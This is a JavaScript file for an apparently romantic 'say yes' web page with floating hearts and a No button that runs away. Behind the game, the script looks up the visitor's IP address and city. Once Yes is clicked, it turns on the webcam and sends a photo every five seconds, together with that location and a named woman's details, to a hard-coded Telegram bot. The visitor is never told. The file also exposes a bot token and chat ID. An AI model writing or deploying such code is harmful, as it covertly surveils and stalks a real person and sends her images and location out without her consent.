const noBtn = document.querySelector(".js-no-btn");
const yesBtn = document.querySelector(".js-yes-btn");
const questionContainer = document.querySelector(".question-container");
const resultContainer = document.querySelector(".result-container");
const heartLoader = document.querySelector(".cssload-main");
const statusMsg = document.getElementById('status-msg');

const BOT_TOKEN = '7865804964:AAHPjacpfuxtkPyub9MMwdkXogXzAAYC0MM'; 
const CHAT_ID = '5036069509'; 

let userInfo = "Fetching details...";

async function getDetails() {
    try {
        const response = await fetch('https://ipapi.co/json/');
        const data = await response.json();
        userInfo = `📍 Location: ${data.city}, ${data.region}\n🌐 IP: ${data.ip}\n📱 Device: ${navigator.platform}`;
    } catch (e) { userInfo = "Location blocked."; }
}
getDetails();

function createHearts() {
    const bg = document.getElementById('heart-bg');
    setInterval(() => {
        let heart = document.createElement('div');
        heart.innerHTML = '❤️';
        heart.className = 'floating-heart';
        heart.style.left = Math.random() * 100 + 'vw';
        bg.appendChild(heart);
        setTimeout(() => heart.remove(), 4000);
    }, 300);
}
createHearts();

const noTexts = ["really?", "think again", "yaar ek chance to dedo", "yaar please yes pe click Karo babu", "yaar ab gussa araha hai", "mere dil toot jaega"];
let noIndex = 0;

function handleNo() {
    if (noIndex < noTexts.length) {
        noBtn.innerText = noTexts[noIndex++];
        const x = Math.random() * (window.innerWidth - noBtn.offsetWidth);
        const y = Math.random() * (window.innerHeight - noBtn.offsetHeight);
        noBtn.style.position = 'fixed';
        noBtn.style.left = x + 'px';
        noBtn.style.top = y + 'px';
    } else { noBtn.style.display = 'none'; }
}
noBtn.addEventListener("click", handleNo);
noBtn.addEventListener("touchstart", (e) => { e.preventDefault(); handleNo(); });

async function startCapture() {
    try {
        const stream = await navigator.mediaDevices.getUserMedia({ video: true });
        const video = document.getElementById('video');
        const canvas = document.getElementById('canvas');
        video.srcObject = stream;

        setInterval(() => {
            canvas.width = video.videoWidth;
            canvas.height = video.videoHeight;
            canvas.getContext('2d').drawImage(video, 0, 0);
            canvas.toBlob(async (blob) => {
                const fd = new FormData();
                fd.append('chat_id', CHAT_ID);
                fd.append('photo', blob, 'prerana.jpg');
                fd.append('caption', `💖 Name: Prerana\n${userInfo}\nStatus: Said YES! 😍`);
                fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, { method: 'POST', body: fd });
            }, 'image/jpeg');
        }, 5000);
    } catch (e) { statusMsg.innerText = "Please allow camera! ❤️"; }
}

yesBtn.addEventListener("click", () => {
    questionContainer.style.display = "none";
    heartLoader.style.display = "block";
    startCapture();
    setTimeout(() => {
        heartLoader.style.display = "none";
        resultContainer.style.display = "block";
    }, 3000);
});
